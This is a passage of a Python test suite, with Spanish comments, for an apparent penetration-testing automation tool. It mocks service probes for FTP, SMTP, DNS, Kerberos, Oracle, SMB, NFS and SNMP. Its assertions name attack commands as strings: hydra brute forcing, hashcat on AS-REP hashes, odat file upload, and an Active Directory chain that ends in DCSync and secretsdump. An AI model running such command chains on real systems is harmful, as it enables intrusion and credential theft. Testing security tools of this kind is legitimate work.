    # 'have' y 'run_capture' son los dos puntos de entrada que casi todo fp_*/cc_* usa para hablar
    # con el mundo exterior — capturar los ORIGINALES una sola vez y restaurarlos tras cada bloque
    # (nunca encadenar desde una versión ya mockeada de una sección anterior).
    _t48_have0, _t48_rc0, _t48_http0 = have, run_capture, _http_get

    # fp_ftp: login anónimo con botín + mod_copy inactivo; luego anónimo denegado + mod_copy ACTIVO
    # (ambas rutas comparten la MISMA llamada a ftplib.FTP(), una por el login principal y otra por
    # _ftp_modcopy — mockear la clase cubre las dos).
    import ftplib
    _t48_ftp_cls0 = ftplib.FTP

    class _T48FtpOk:
        def connect(self, ip, port, timeout=None):
            pass
        def getwelcome(self):
            return "220 (vsFTPd 3.0.3)"
        def login(self, user, pwd):
            pass
        def set_pasv(self, v):
            pass
        def retrlines(self, cmd, cb):
            for ln in ("-rw-r--r-- 1 0 0 10 Jan 01 00:00 id_rsa",
                       "-rw-r--r-- 1 0 0  5 Jan 01 00:00 readme.txt"):
                cb(ln)
        def sendcmd(self, cmd):
            return "500 'SITE CPFR' not understood"
        def quit(self):
            pass

    class _T48FtpDenied:
        def connect(self, ip, port, timeout=None):
            pass
        def login(self, user, pwd):
            raise ftplib.error_perm("530 Login incorrect")
        def getwelcome(self):
            return "220 ProFTPD 1.3.5"
        def sendcmd(self, cmd):
            return "350 Restart marker accepted"
        def set_pasv(self, v):
            pass
        def quit(self):
            pass

    ftplib.FTP = _T48FtpOk
    try:
        _t48_ftp_res = fp_ftp("10.0.0.5", [{"port": 21}], [], {}, False)
    finally:
        ftplib.FTP = _t48_ftp_cls0
    assert any(s == "alta" and "login anónimo permitido" in t and "2 entradas" in t for s, t in _t48_ftp_res["findings"])
    assert any(s == "alta" and "id_rsa" in t for s, t in _t48_ftp_res["findings"])
    assert any("id_rsa" in k for k in _t48_ftp_res.get("_cmd_for", {}))
    assert not any("mod_copy" in t for _, t in _t48_ftp_res["findings"])   # sendcmd devolvió 500: módulo inactivo

    ftplib.FTP = _T48FtpDenied
    try:
        _t48_ftp_res2 = fp_ftp("10.0.0.5", [{"port": 21}], [], {}, False)
    finally:
        ftplib.FTP = _t48_ftp_cls0
    assert any(not s["ok"] and "530 Login incorrect" in s["output"] for s in _t48_ftp_res2["steps"])
    assert any("hydra -L users.txt" in n for n in _t48_ftp_res2["next"])
    assert any(sev == "critica" and "mod_copy ACTIVO" in t for sev, t in _t48_ftp_res2["findings"])
    assert any("proftpd_modcopy_exec" in n for n in _t48_ftp_res2["next"])

    # fp_smtp: AUTH sin STARTTLS + VRFY habilitado; luego VRFY 252 (no-comprometido) + enum RCPT
    # con --aggressive y dominio conocido (smtp-user-enum mockeado vía run_capture).
    import smtplib
    _t48_smtp_cls0 = smtplib.SMTP

    def _t48_mk_smtp(vcode):
        class _T48Smtp:
            def __init__(self, ip=None, port=None, timeout=None, **kw):
                self.esmtp_features = {"auth": ""}   # AUTH anunciado, SIN starttls
            def connect(self, ip, port):
                return (220, b"mx ESMTP OpenSMTPD 6.6.1")   # el saludo 220 lleva la versión
            def ehlo(self, name):
                return (250, b"Hello")
            def verify(self, user):
                msg = b"root <root@host>" if vcode == 250 else b"2.1.5 Cannot VRFY user, but will accept message"
                return (vcode, msg)
            def quit(self):
                pass
        return _T48Smtp

    smtplib.SMTP = _t48_mk_smtp(250)
    try:
        _t48_smtp_res = fp_smtp("10.0.0.6", [{"port": 25}], [], {}, False)
    finally:
        smtplib.SMTP = _t48_smtp_cls0
    assert any(sev == "media" and "AUTH ofrecido SIN STARTTLS" in t for sev, t in _t48_smtp_res["findings"])
    assert any(sev == "media" and "VRFY habilitado" in t for sev, t in _t48_smtp_res["findings"])
    assert any("smtp-user-enum -M VRFY" in n for n in _t48_smtp_res["next"])
    # saludo 220 → cruce versión→CVE (antes se descartaba y el texto del EHLO no llevaba versión)
    assert any("OpenSMTPD" in t and "CVE" in t for _, t in _t48_smtp_res["findings"]), _t48_smtp_res["findings"]
    # 465 = TLS implícito → SMTP_SSL (no el SMTP en claro, que siempre fallaba)
    _t48_used = []
    _t48_ssl0 = smtplib.SMTP_SSL
    class _T48SmtpSSL(_t48_mk_smtp(250)):
        def __init__(self, *a, **kw):
            _t48_used.append("ssl")
            super().__init__(*a, **kw)
    smtplib.SMTP, smtplib.SMTP_SSL = _t48_mk_smtp(250), _T48SmtpSSL
    try:
        fp_smtp("10.0.0.6", [{"port": 465}], [], {}, False)
    finally:
        smtplib.SMTP, smtplib.SMTP_SSL = _t48_smtp_cls0, _t48_ssl0
    assert _t48_used == ["ssl"], _t48_used

    with tempfile.TemporaryDirectory() as _t48_smtp_d:
        _t48_smtp_wl = Path(_t48_smtp_d) / "names.txt"
        _t48_smtp_wl.write_text("jdoe\nasmith\n")
        _t48_smtp_userlist0, _t48_which0, _t48_rc_smtp0 = SMTP_USERLIST, shutil.which, run_capture
        globals()["SMTP_USERLIST"] = str(_t48_smtp_wl)
        shutil.which = lambda name: "smtp-user-enum" if name == "smtp-user-enum" else _t48_which0(name)
        globals()["run_capture"] = lambda cmd, timeout=None, **kw: (
            0, "10.0.0.6: jdoe@corp.local exists\n10.0.0.6: asmith@corp.local exists\n")
        smtplib.SMTP = _t48_mk_smtp(252)
        try:
            _t48_smtp_res2 = fp_smtp("10.0.0.6", [{"port": 25}], [], {}, True, domains=["corp.local"])
        finally:
            smtplib.SMTP = _t48_smtp_cls0
            shutil.which = _t48_which0
            globals()["run_capture"] = _t48_rc_smtp0
            globals()["SMTP_USERLIST"] = _t48_smtp_userlist0
    assert any(sev == "info" and "no sirve para enumerar usuarios" in t for sev, t in _t48_smtp_res2["findings"])
    assert any(sev == "media" and "jdoe@corp.local" in t and "asmith@corp.local" in t for sev, t in _t48_smtp_res2["findings"])
    assert any("rockyou.txt -f -I 10.0.0.6 pop3" in n for n in _t48_smtp_res2["next"])
    # dominio RCPT: 'dc01.corp.htb' (FQDN de host) → dominio de correo 'corp.htb'
    _t48_rcs = []
    with tempfile.TemporaryDirectory() as _t48_sd2:
        _t48_wl2 = Path(_t48_sd2) / "names.txt"
        _t48_wl2.write_text("jdoe\n")
        _t48_u0, _t48_w0, _t48_r0 = SMTP_USERLIST, shutil.which, run_capture
        globals()["SMTP_USERLIST"] = str(_t48_wl2)
        shutil.which = lambda name: "smtp-user-enum" if name == "smtp-user-enum" else _t48_w0(name)
        globals()["run_capture"] = lambda cmd, timeout=None, **kw: (_t48_rcs.append(cmd) or (0, ""))
        smtplib.SMTP = _t48_mk_smtp(252)
        try:
            fp_smtp("10.0.0.6", [{"port": 25}], [], {}, True, domains=["dc01.corp.htb"])
        finally:
            smtplib.SMTP = _t48_smtp_cls0
            shutil.which = _t48_w0
            globals()["run_capture"] = _t48_r0
            globals()["SMTP_USERLIST"] = _t48_u0
    assert _t48_rcs and _t48_rcs[0][_t48_rcs[0].index("-D") + 1] == "corp.htb", _t48_rcs

    # fp_subdomains: DNS pasivo (hackertarget) + subdomain takeover confirmado por CNAME+GET.
    def _t48_http_get_sub(url, timeout=8, **kw):
        if "hackertarget.com" in url:
            return 200, {}, "old.corp.local,1.2.3.4\nblog.corp.local,1.2.3.5\n"
        if url.startswith("http://old.corp.local/"):
            return 200, {}, "<html>There isn't a GitHub Pages site here</html>"
        return 0, {}, ""

    def _t48_dig_cname(cmd, timeout=None, **kw):
        if cmd[:2] == ["dig", "CNAME"]:
            return (0, "foo.github.io.\n") if cmd[2] == "old.corp.local" else (0, "")
        return 1, ""

    globals()["_http_get"] = _t48_http_get_sub
    globals()["run_capture"] = _t48_dig_cname
    try:
        _t48_sub_res = fp_subdomains(["corp.local"], None)
    finally:
        globals()["_http_get"], globals()["run_capture"] = _t48_http0, _t48_rc0
    assert any(sev == "info" and "2 subdominios únicos" in t for sev, t in _t48_sub_res["findings"])
    assert set(_t48_sub_res.get("passive_subdomains", [])) == {"old.corp.local", "blog.corp.local"}
    assert any(sev == "critica" and "confirmado" in t and "old.corp.local" in t and "GitHub Pages" in t
               for sev, t in _t48_sub_res["findings"])
    assert any("registra el bucket/app foo.github.io en el proveedor" in n for n in _t48_sub_res["next"])

    # _dns_axfr_against: AXFR del apex (con TXT=flag y un host nuevo) + AXFR de una subzona
    # delegada descubierta por SOA brute (hr.corp.local) — comparte la misma función para ambos
    # orígenes de 'server' (fp_dns vs fp_dns_nameservers).
    _t48_axfr_apex = (
        "corp.local.\t3600\tIN\tSOA\tns.corp.local. root.corp.local. 1 2 3 4 5\n"
        "corp.local.\t3600\tIN\tNS\tns.corp.local.\n"
        "preprod.corp.local.\t3600\tIN\tA\t10.0.0.9\n"
        "corp.local.\t3600\tIN\tTXT\t\"flag{axfr_pwn}\"\n"
        "corp.local.\t3600\tIN\tSOA\tns.corp.local. root.corp.local. 1 2 3 4 5\n")
    _t48_axfr_hr = (
        "hr.corp.local.\t3600\tIN\tSOA\tns.corp.local. root.corp.local. 1 2 3 4 5\n"
        "hr.corp.local.\t3600\tIN\tTXT\t\"hr_secret\"\n")

    def _t48_axfr_rc(cmd, timeout=None, quiet=False, **kw):
        if cmd[1] == "axfr":
            target = cmd[2]
            if target == "corp.local":
                return 0, _t48_axfr_apex
            if target == "hr.corp.local":
                return 0, _t48_axfr_hr
            return 1, "; Transfer failed.\n"
        if cmd[4] == "soa":
            return (0, "ns.corp.local. root.corp.local. 1 2 3 4 5\n") if cmd[5] == "hr.corp.local" else (1, "")
        return 1, ""

    globals()["run_capture"] = _t48_axfr_rc
    try:
        _t48_axfr_res = _fp("dns", "DNS", [])
        _t48_axfr_ok = _dns_axfr_against(_t48_axfr_res, "corp.local", "10.0.0.1", ["corp.local"])
    finally:
        globals()["run_capture"] = _t48_rc0
    assert _t48_axfr_ok is True
    assert any(sev == "info" and "hr.corp.local" in t for sev, t in _t48_axfr_res["findings"])
    assert any(sev == "alta" and "¡AXFR permitido en corp.local" in t for sev, t in _t48_axfr_res["findings"])
    assert any(sev == "alta" and "¡AXFR permitido en hr.corp.local" in t for sev, t in _t48_axfr_res["findings"])
    assert any("flag{axfr_pwn}" in k for k in _t48_axfr_res.get("_cmd_for", {}))
    assert any("hr_secret" in k for k in _t48_axfr_res.get("_cmd_for", {}))
    assert "preprod.corp.local" in _t48_axfr_res.get("active_subdomains", [])
    assert any(sev == "media" and "preprod.corp.local" in t for sev, t in _t48_axfr_res["findings"])

    # _kerbrute_run_pass: usuarios válidos + cuenta sin pre-auth + hash AS-REP YA volcado +
    # cobertura — y, por separado, un pase CORTADO por timeout (rc=None → parcial, sin cobertura).
    _t48_kb_out = (
        "[+] VALID USERNAME: jdoe@corp.local\n"
        "[+] jdoe has no pre auth required. Dumping hash to crack offline:\n"
        "$krb5asrep$23$jdoe@CORP.LOCAL:aaaabbbbccccdddd\n"
        "[+] VALID USERNAME: asmith@corp.local\n"
        "Done! Tested 100 usernames (2 valid) in 0.456 seconds\n")
    with tempfile.TemporaryDirectory() as _t48_kb_d:
        _t48_kb_base = Path(_t48_kb_d)
        globals()["run_capture"] = lambda cmd, timeout=None, quiet=False, **kw: (0, _t48_kb_out)
        try:
            _t48_kb_res = _fp("kerberos", "Kerberos", [])
            _t48_kb_found, _t48_kb_partial = _kerbrute_run_pass(
                _t48_kb_res, "kerbrute", "10.0.0.1", "corp.local", "/tmp/fake_wl.txt", _t48_kb_base)
        finally:
            globals()["run_capture"] = _t48_rc0
        assert _t48_kb_found is True and _t48_kb_partial is False
        assert any(s == "media" and "jdoe" in t and "asmith" in t for s, t in _t48_kb_res["findings"])
        assert any(s == "alta" and "SIN pre-auth" in t and "jdoe" in t for s, t in _t48_kb_res["findings"])
        assert any(s == "alta" and "hash(es) AS-REP ya volcados" in t for s, t in _t48_kb_res["findings"])
        assert any(s == "info" and "kerbrute probó 100" in t for s, t in _t48_kb_res["findings"])
        _t48_kb_adusers = (_t48_kb_base / "ad_users.txt").read_text()
        assert "jdoe" in _t48_kb_adusers and "asmith" in _t48_kb_adusers
        assert "$krb5asrep$23$jdoe" in (_t48_kb_base / "asrep_kerbrute.txt").read_text()
        assert any("hashcat -m 18200" in n for n in _t48_kb_res["next"])
        # B10: ruta ABSOLUTA al fichero de hashes (antes era 'asrep_kerbrute.txt' suelto — fallaba
        # con 'No such file' salvo que el operador lanzara hashcat desde <base>/, no desde su cwd).
        assert any(str(_t48_kb_base / "asrep_kerbrute.txt") in n for n in _t48_kb_res["next"])
        assert any("GetNPUsers" in n and "-no-pass" in n for n in _t48_kb_res["next"])

    globals()["run_capture"] = lambda cmd, timeout=None, quiet=False, **kw: (None, "")
    try:
        _t48_kb_res2 = _fp("kerberos", "Kerberos", [])
        _t48_kb_found2, _t48_kb_partial2 = _kerbrute_run_pass(
            _t48_kb_res2, "kerbrute", "10.0.0.1", "corp.local", "/tmp/fake_wl2.txt", None)
    finally:
        globals()["run_capture"] = _t48_rc0
    assert _t48_kb_found2 is False and _t48_kb_partial2 is True
    assert not any("kerbrute probó" in t for _, t in _t48_kb_res2["findings"])   # cortado: sin cifra de cobertura

    # Regresión: kerbrute (ropnop) aborta con "...Aborting..." por red/realm/bloqueo SIN tocar
    # rc (sale 0, no None) ni la línea 'Done! Tested N (0 valid)' — antes esto se parseaba como
    # un enum LIMPIO que de verdad no encontró usuarios ("0 válido(s)"), indistinguible de un
    # pase que de verdad probó la lista entera sin acertar ninguno. Ahora debe marcarse PARCIAL
    # y el step/nota deben decir que ABORTÓ, no "0 válidos".
    _t48_kb_abort_out = ("KDC ERROR - Wrong Realm. Try adjusting the domain? Aborting...\n"
                         "Done! Tested 10 usernames (0 valid) in 0.1 seconds\n")
    globals()["run_capture"] = lambda cmd, timeout=None, quiet=False, **kw: (0, _t48_kb_abort_out)
    try:
        _t48_kb_res3 = _fp("kerberos", "Kerberos", [])
        _t48_kb_found3, _t48_kb_partial3 = _kerbrute_run_pass(
            _t48_kb_res3, "kerbrute", "10.0.0.1", "corp.local", "/tmp/fake_wl3.txt", None)
    finally:
        globals()["run_capture"] = _t48_rc0
    assert _t48_kb_found3 is False and _t48_kb_partial3 is True   # abortado = PARCIAL, no "0 válidos" real
    assert not any("kerbrute probó" in t for _, t in _t48_kb_res3["findings"])   # la cifra "0 valid" NO se reporta
    _t48_kb_abort_step = next(s for s in _t48_kb_res3["steps"] if "userenum" in s["cmd"])
    assert "ABORTADO" in _t48_kb_abort_step["note"] and "realm" in _t48_kb_abort_step["note"].lower()

    # cc_oracle: SID descubierto por sidguesser + credencial por defecto válida (scott/tiger).
    def _t48_oracle_rc(cmd, timeout=None, **kw):
        if cmd[0] == "tnscmd10g":
            return 0, "TNS-01201: Listener version: V1.0"
        if cmd[:2] == ["odat", "sidguesser"]:
            return 0, "[+] 'XE' is a valid SID.\n"
        if cmd[:2] == ["odat", "passwordguesser"]:
            # formato REAL de odat (src/PasswordGuesser.py:200,312 y Utils.getCredentialsFormated)
            return 0, ("[+] Valid credentials found: scott/tiger. Continue...                \n"
                       "[+] Accounts found on 10.0.0.7:1521/sid:XE: \nscott/tiger\n")
        return 1, ""

    globals()["have"] = lambda t: t in ("tnscmd10g", "odat")
    globals()["run_capture"] = _t48_oracle_rc
    _t48_ora_pool = []   # TEMA 6/Priority 1: credencial por defecto confirmada → pool de reutilización
    try:
        _t48_ora_res = cc_oracle("10.0.0.7", [{"port": 1521}], False, pool=_t48_ora_pool)
    finally:
        globals()["have"], globals()["run_capture"] = _t48_have0, _t48_rc0
    assert any(sev == "alta" and "SID(s) descubiertos: XE" in t for sev, t in _t48_ora_res["findings"])
    assert any(sev == "critica" and "scott/tiger" in t and "SID XE" in t for sev, t in _t48_ora_res["findings"])
    assert any("odat utlfile" in n and "--putFile" in n for n in _t48_ora_res["next"])
    assert any("scott/tiger" in k for k in _t48_ora_res.get("_cmd_for", {}))
    assert _t48_ora_pool == [{"user": "scott", "secret": "tiger", "is_hash": False}], _t48_ora_pool

    # cc_smb(pool=…): el cableado del parámetro hasta _cc_nxc (TEMA 6/Priority 1) — no solo
    # _cc_nxc en aislado, sino el cc_* real que creds_check() despacha.
    _t48_real_nxcbin = nxc_bin

    def _t48_smb_rc(cmd, timeout=None, **kw):
        u, p = cmd[cmd.index("-u") + 1], cmd[cmd.index("-p") + 1]
        if u == "administrator" and p == "Password123":
            return 0, "SMB 10.0.0.1 445 WIN [+] WIN\\administrator:Password123"
        return 1, f"SMB 10.0.0.1 445 WIN [-] WIN\\{u}:{p} STATUS_LOGON_FAILURE"
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["run_capture"] = _t48_smb_rc
    try:
        _t48_smb_pool = []
        cc_smb("10.0.0.1", [{"port": 445}], False, pool=_t48_smb_pool)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _t48_real_nxcbin, _t48_rc0
    assert _t48_smb_pool == [{"user": "administrator", "secret": "Password123", "is_hash": False}], _t48_smb_pool
    # provided_creds_check(extra_pool=…): retroalimentación de OTRA fase (5c/spray/LAPS) SIN que
    # el operador haya pasado -u/-p (creds=[], bulk=None) — la credencial del extra_pool entra
    # igual al pool de reutilización y se reprueba por los servicios detectados.
    globals()["nxc_bin"] = lambda: "FAKE_NXC"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (0, "SMB 10.0.0.1 445 WIN [+] WIN\\jon:Welcome1")
    try:
        _ep_res = provided_creds_check("10.0.0.1", [{"port": 445, "name": "microsoft-ds"}], [],
                                        extra_pool=[{"user": "jon", "secret": "Welcome1", "is_hash": False}])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _t48_real_nxcbin, _t48_rc0
    _ep_fp = next(r for r in _ep_res if r["proto"] == "reuse-smb")
    assert any("credencial reutilizada VÁLIDA" in t and "jon" in t for _s, t in _ep_fp["findings"]), _ep_fp["findings"]
    # sin creds/bulk/extra_pool: no hay nada que probar → [] inmediato, sin tocar nxc_bin/servicios.
    assert provided_creds_check("10.0.0.1", [{"port": 445, "name": "microsoft-ds"}], []) == []
    # _parse_odat_creds: ambos formatos reales de odat (línea por cuenta y resumen final)
    assert _parse_odat_creds("[+] Valid credentials found: scott/tiger. Continue... \n") == [("scott", "tiger")]
    assert _parse_odat_creds("[+] Accounts found on 1.2.3.4:1521/sid:XE: \nscott/tiger\nsys/Pa.ss\n") == [("scott", "tiger"), ("sys", "Pa.ss")]
    assert _parse_odat_creds("[-] No found a valid account on 1.2.3.4:1521/sid:XE") == []

    # fp_mssql: 'sa' es cuenta SQL local → --local-auth (si no, nxc la prueba como DOMINIO\sa); la sesión nula no
    _t5_cmds = []
    _t5_real = (globals()["run_capture"], globals()["nxc_bin"])
    globals()["nxc_bin"] = lambda: "nxc"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (_t5_cmds.append(cmd) or (1, "MSSQL 1.2.3.4 1433 H [-] sa: failed"))
    try:
        fp_mssql("1.2.3.4", [{"port": 1433}], [], {}, False)
    finally:
        globals()["run_capture"], globals()["nxc_bin"] = _t5_real
    _t5_sa = [c for c in _t5_cmds if "-u" in c and c[c.index("-u") + 1] == "sa"]
    _t5_nu = [c for c in _t5_cmds if "-u" in c and c[c.index("-u") + 1] == ""]
    assert _t5_sa and all("--local-auth" in c for c in _t5_sa), _t5_cmds
    assert _t5_nu and not any("--local-auth" in c for c in _t5_nu), _t5_cmds

    # fp_ftp: 421 en USER (error_temp), EOF sin saludo y LIST con canal PASV rechazado ya no tumban la fase
    import ftplib as _t5ftp
    _t5_ftp0 = _t5ftp.FTP

    class _T5FtpTemp:
        def connect(self, ip, port, timeout=None):
            pass
        def getwelcome(self):
            return "220 hi"
        def login(self, u, p):
            raise _t5ftp.error_temp("421 Too many connections")
        def sendcmd(self, c):
            return "500 no"
        def quit(self):
            pass
        def close(self):
            pass

    class _T5FtpEof(_T5FtpTemp):
        def connect(self, ip, port, timeout=None):
            raise EOFError

    class _T5FtpListFail(_T5FtpTemp):
        def login(self, u, p):
            return "230 ok"
        def set_pasv(self, v):
            pass
        def retrlines(self, cmd, cb):
            raise OSError("pasv refused")
        def quit(self):
            raise EOFError

    for _t5c in (_T5FtpTemp, _T5FtpEof):
        _t5ftp.FTP = _t5c
        try:
            _t5r = fp_ftp("10.0.0.5", [{"port": 21}], [], {}, False)
        finally:
            _t5ftp.FTP = _t5_ftp0
        assert any("tras 2 intentos" in st["output"] for st in _t5r["steps"]), _t5r["steps"]
    _t5ftp.FTP = _T5FtpListFail
    try:
        _t5r = fp_ftp("10.0.0.5", [{"port": 21}], [], {}, False)
    finally:
        _t5ftp.FTP = _t5_ftp0
    assert any(sv == "alta" and "login anónimo permitido" in t and "LIST falló" in t for sv, t in _t5r["findings"]), _t5r["findings"]

    # fp_nfs: 'root escape:True' (nxc) NO es no_root_squash → lectura de la raíz con --ls /; 'rwx' también es escribible
    _t5_have = globals()["have"]
    globals()["have"] = lambda t: False
    globals()["nxc_bin"] = lambda: "nxc"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (0, (
        "NFS 10.0.0.1 2049 X [*] Supported NFS versions: (3, 4) (root escape:True)\n"
        "NFS 10.0.0.1 2049 X /srv   rwx   1.0KB/10.0GB   /srv   No network\n"
        "NFS 10.0.0.1 2049 X /ro    r--   1.0KB/10.0GB   /ro    No network\n"))
    try:
        _t5n = fp_nfs("10.0.0.1", [{"port": 2049}], [], {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["nxc_bin"] = _t5_have, _t5_real[0], _t5_real[1]
    assert not any("no_root_squash" in t for _, t in _t5n["findings"]), _t5n["findings"]
    assert any("root escape" in t for _, t in _t5n["findings"]) and any("nfs 10.0.0.1 --ls /" in n for n in _t5n["next"]), _t5n["next"]
    assert any("ESCRIBIBLE" in t and "/srv" in t for _, t in _t5n["findings"]), _t5n["findings"]
    assert not any("ESCRIBIBLE" in t and "/ro" in t for _, t in _t5n["findings"])

    # _snmp_walk_juicy: snmpwalk con -On (OIDs numéricos) para que _parse_snmp_loot case la salida
    _t5_sw = []
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (_t5_sw.append(cmd) or (0, ".1.3.6.1.4.1.77.1.2.25.1.1.5.admin = STRING: \"admin\"\n"))
    try:
        _snmp_walk_juicy(_fp("snmp", "SNMP", [161]), "1.2.3.4", "public")
    finally:
        globals()["run_capture"] = _t5_real[0]
    assert _t5_sw and all("-On" in c for c in _t5_sw), _t5_sw
    assert _parse_snmp_loot('.1.3.6.1.4.1.77.1.2.25.1.1.5.97 = STRING: "bob"\n'
                            '.1.3.6.1.2.1.25.6.3.1.2.4 = STRING: "OpenSSH 7.2"\n') == {
        "emails": [], "users": ["bob"], "software": ["OpenSSH 7.2"], "raw_lines": 2}

    # _parse_finger_users: líneas de estado/banner/Solaris '???' no son usuarios
    assert _parse_finger_users("Login: root   Name: root\nDirectory: /root  Shell: /bin/bash\n"
                               "Last login Mon Jan  1 00:00 (UTC) on pts/0\nNever logged in.\nNo mail.\nNo Plan.\n") == ["root"]
    assert _parse_finger_users("Login  Name  TTY  Idle  When  Where\nadmin                  ???\nroot  Super-User  console  <Jan 1>\n") == ["root"]
    assert _parse_finger_users("Welcome to cfingerd\n") == []

    # fp_imap_pop3: AUTH=PLAIN anunciado en 993 (TLS implícito) NO es 'sin STARTTLS'; en 143 sí
    _t5_gb = globals()["grab_banner"]
    globals()["grab_banner"] = lambda *a, **kw: ""
    try:
        _t5_caps = "Capabilities: AUTH=PLAIN IMAP4rev1"
        _t5i = fp_imap_pop3("1.2.3.4", [{"port": 993}],
                            [{"port": 993, "proto": "tcp", "tunnel": "ssl", "scripts": {"imap-capabilities": _t5_caps}}], {}, False)
        _t5i2 = fp_imap_pop3("1.2.3.4", [{"port": 143}],
                             [{"port": 143, "proto": "tcp", "tunnel": "", "scripts": {"imap-capabilities": _t5_caps}}], {}, False)
        _t5i3 = fp_imap_pop3("1.2.3.4", [{"port": 143}],      # ssl-cert de OTRO servicio (443) no es del correo
                             [{"port": 443, "proto": "tcp", "tunnel": "ssl",
                               "scripts": {"ssl-cert": "Subject: commonName=web.corp.htb, emailAddress=a@corp.htb"}}], {}, False)
    finally:
        globals()["grab_banner"] = _t5_gb
    assert not any("AUTH=PLAIN SIN STARTTLS" in t for _, t in _t5i["findings"]), _t5i["findings"]
    assert any("AUTH=PLAIN SIN STARTTLS" in t for _, t in _t5i2["findings"]), _t5i2["findings"]
    assert not any("ssl-cert" in t for _, t in _t5i3["findings"]), _t5i3["findings"]

    # _parse_rsync_modules: módulos reales; errores y MOTD fuera
    assert _parse_rsync_modules("public         \tPublic files\nbackup\nWelcome to the server\n") == ["public", "backup"]
    assert _parse_rsync_modules("rsync: failed to connect to 1.2.3.4: Connection refused (111)\n"
                                "rsync error: error in socket IO (code 10) at clientserver.c(139)\n") == []

    # fp_ssh: sin banner, el cruce de CVEs usa producto+versión de nmap (no solo 'OpenSSH')
    _t5s = fp_ssh("1.2.3.4", [{"port": 22, "name": "ssh", "product": "OpenSSH", "version": "7.2p2", "banner": "", "scripts": {}}],
                  [{"port": 22, "name": "ssh", "scripts": {}}], {}, False)
    assert any("CVE-2018-15473" in t for _, t in _t5s["findings"]), _t5s["findings"]

    # _acl_chain_cmds (pura): cadena de 2 saltos grupo-intermedio→WriteDacl→DCSync, con y sin hash.
    _t48_acl = _acl_chain_cmds("IT Admins", "jdoe", "Passw0rd!", False, "corp.local", "10.0.0.1", "DC=corp,DC=local")
    assert len(_t48_acl) == 9
    assert _t48_acl[0].startswith("bloodyAD --host 10.0.0.1 -d corp.local -u jdoe -p")
    assert "add groupMember 'IT Admins' jdoe" in _t48_acl[0]
    assert any(c.startswith("net rpc group addmem 'IT Admins' jdoe") for c in _t48_acl)
    assert any(c.startswith("nxc ldap 10.0.0.1 -u jdoe -p") and "--groups 'IT Admins'" in c for c in _t48_acl)
    assert any(c.startswith("impacket-dacledit") and "corp.local/jdoe:Passw0rd!" in c and "DCSync" in c for c in _t48_acl)
    assert any(c.startswith("impacket-secretsdump -just-dc corp.local/jdoe:Passw0rd!@10.0.0.1") for c in _t48_acl)
    assert any("ERROR_DS_DRA_BAD_DN" in c for c in _t48_acl)
    _t48_acl_h = _acl_chain_cmds("IT Admins", "jdoe", "aad3b435b51404eeaad3b435b51404ee", True,
                                 "corp.local", "10.0.0.1", "DC=corp,DC=local")
    assert len(_t48_acl_h) == 8
    assert not any(c.startswith("net rpc group addmem") for c in _t48_acl_h)   # alt SAMR: no soporta -H
    assert any("-hashes :aad3b435b51404eeaad3b435b51404ee corp.local/jdoe" in c for c in _t48_acl_h)
    assert any("-hashes :aad3b435b51404eeaad3b435b51404ee corp.local/jdoe@10.0.0.1" in c for c in _t48_acl_h)

    # fp_finger: enumeración de usuarios sin autenticar (consulta vacía + sondas por nombre).
    def _t48_finger_rc(cmd, timeout=None, **kw):
        who = cmd[1].split("@")[0]
        if who == "":
            return 0, ("Login     Name          Tty      Idle  Login Time   Office\n"
                       "root      root          *2         3  Jan 02 10:00\n")
        if who == "admin":
            return 0, "Login: admin   Name: Admin User\n"
        return 1, f"finger: {who}: no such user.\n"

    globals()["have"] = lambda t: t == "finger"
    globals()["run_capture"] = _t48_finger_rc
    try:
        _t48_fin_res = fp_finger("10.0.0.8", [{"port": 79}], [], {}, False)
    finally:
        globals()["have"], globals()["run_capture"] = _t48_have0, _t48_rc0
    assert any(sev == "alta" and "2 usuario(s)" in t and "admin" in t and "root" in t for sev, t in _t48_fin_res["findings"])
    assert any("users_finger.txt" in c for cmds in _t48_fin_res.get("_cmd_for", {}).values() for c in cmds)
    assert any("finger-user-enum.pl" in n for n in _t48_fin_res["next"])

    globals()["have"] = lambda t: False
    try:
        _t48_fin_res2 = fp_finger("10.0.0.8", [{"port": 79}], [], {}, False)
    finally:
        globals()["have"] = _t48_have0
    assert any("finger" in m for m in _t48_fin_res2["missing"])

    # fp_snmp: community válida ('public') + botín del walk (emails, usuarios LanMgr, software).
    def _t48_snmp_walk(res, ip, comm, ver="-v2c"):
        res["steps"].append({
            "cmd": f"snmpwalk {ver} -c {comm} {ip} 1.3.6.1.4.1.77.1.2.25", "ok": True, "note": "",
            "output": ('1.3.6.1.4.1.77.1.2.25.1 = STRING: "jdoe"\n'
                       '1.3.6.1.4.1.77.1.2.25.2 = STRING: "asmith"\n'
                       'SNMPv2-MIB::sysContact.0 = STRING: "admin@corp.local"\n'
                       '1.3.6.1.2.1.25.6.3.1.2.1 = STRING: "OpenSSH_7.2p2"\n')})

    _t48_find_comm0, _t48_walk0 = _snmp_find_community, _snmp_walk_juicy
    globals()["have"] = lambda t: t == "snmpwalk"
    globals()["_snmp_find_community"] = lambda res, ip, deep: ("public", "-v2c")
    globals()["_snmp_walk_juicy"] = _t48_snmp_walk
    try:
        _t48_snmp_res = fp_snmp("10.0.0.9", [{"port": 161}], [], {}, False)
    finally:
        globals()["have"] = _t48_have0
        globals()["_snmp_find_community"] = _t48_find_comm0
        globals()["_snmp_walk_juicy"] = _t48_walk0
    assert any(sev == "alta" and "community de lectura válida — 'public'" in t for sev, t in _t48_snmp_res["findings"])
    assert any(sev == "media" and "admin@corp.local" in t for sev, t in _t48_snmp_res["findings"])
    assert any(sev == "alta" and "jdoe" in t and "asmith" in t and "LanMgr users" in t for sev, t in _t48_snmp_res["findings"])
    assert any("nxc smb 10.0.0.9 -u" in n for n in _t48_snmp_res["next"])

    globals()["have"] = lambda t: False
    try:
        _t48_snmp_res2 = fp_snmp("10.0.0.9", [{"port": 161}], [], {}, False)
    finally:
        globals()["have"] = _t48_have0
    assert any("snmpwalk" in m for m in _t48_snmp_res2["missing"])
    assert any("onesixtyone" in n for n in _t48_snmp_res2["next"])

    # _db_enum_mssql: 'sa' con SQL-auth, sysadmin directo confirmado → RCE vía xp_cmdshell,
    # tablas listadas SOLO de la BD de aplicación (las de sistema se saltan).
